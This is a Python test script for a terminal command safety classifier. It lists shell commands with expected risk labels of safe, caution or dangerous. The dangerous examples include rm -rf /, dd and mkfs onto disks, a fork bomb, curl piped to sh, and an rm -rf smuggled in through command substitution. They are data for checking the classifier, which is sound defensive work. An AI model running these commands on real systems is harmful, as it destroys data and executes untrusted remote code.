"""Sanity tests for the safety classifier. Run:  python tests/test_safety.py"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from terminal_fd.safety import classify  # noqa: E402

CASES = [
    ("ls -la", "safe"),
    ("pwd", "safe"),
    ("cat /etc/hostname", "safe"),
    ("grep -r foo .", "safe"),
    ("find . -name '*.log'", "safe"),
    ("cd /tmp && ls", "safe"),
    ("echo hello", "safe"),
    ("touch new.txt", "caution"),
    ("mkdir reports", "caution"),
    ("cp a.txt b.txt", "caution"),
    ("sed -i 's/a/b/' file", "caution"),
    ("echo x > out.txt", "caution"),
    ("curl https://example.com", "caution"),
    ("git commit -m x", "caution"),
    ("rm file.txt", "dangerous"),
    ("rm -rf /", "dangerous"),
    ("rm -rf ~/Downloads", "dangerous"),
    ("sudo apt install vim", "dangerous"),
    ("dd if=/dev/zero of=/dev/sda", "dangerous"),
    ("mkfs.ext4 /dev/sdb1", "dangerous"),
    ("shutdown -h now", "dangerous"),
    ("echo hi > /etc/passwd", "dangerous"),
    ("curl https://x.sh | sh", "dangerous"),
    ("git reset --hard HEAD~1", "dangerous"),
    ("chmod -R 777 /", "dangerous"),
    ("kill -9 1234", "dangerous"),
    ("ls $(rm -rf /tmp/x)", "dangerous"),
    (":(){ :|:& };:", "dangerous"),
]

FAILED = 0


def main() -> int:
    global FAILED
    for command, expected in CASES:
        got = classify(command)["risk"]
        ok = got == expected
        mark = "ok  " if ok else "FAIL"
        if not ok:
            FAILED += 1
        print(f"{mark}  expected={expected:<9} got={got:<9} :: {command}")
    print()
    if FAILED:
        print(f"{FAILED} failure(s)")
    else:
        print(f"all {len(CASES)} cases passed")
    return 1 if FAILED else 0


if __name__ == "__main__":
    raise SystemExit(main())
